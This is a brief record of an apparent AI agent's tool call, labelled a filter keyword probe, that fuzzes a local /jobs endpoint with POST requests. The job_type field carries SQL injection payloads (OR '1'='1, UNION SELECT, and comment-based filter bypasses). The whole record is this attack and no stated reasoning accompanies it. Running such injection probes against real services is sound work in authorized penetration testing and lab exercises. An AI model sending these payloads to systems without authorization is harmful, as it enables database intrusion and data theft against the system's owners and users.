# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"job_type\":\"{{params(p)}}\"}","concurrent":3,"content-type":"application/json","fuzztag":true,"max-body-size":1024,"max-requests":5,"method":"POST","url":"http://127.0.0.1:8000/jobs","variables":{"p":["back-end' OR '1'='1","back-end' UNION SELECT 1,2,3,4-- -","back-end' AND 1=1-- -","back-end' or '1'='1","back-end'/**/OR/**/1=1-- -"]}},"identifier":"filter_keyword_probe"}
```

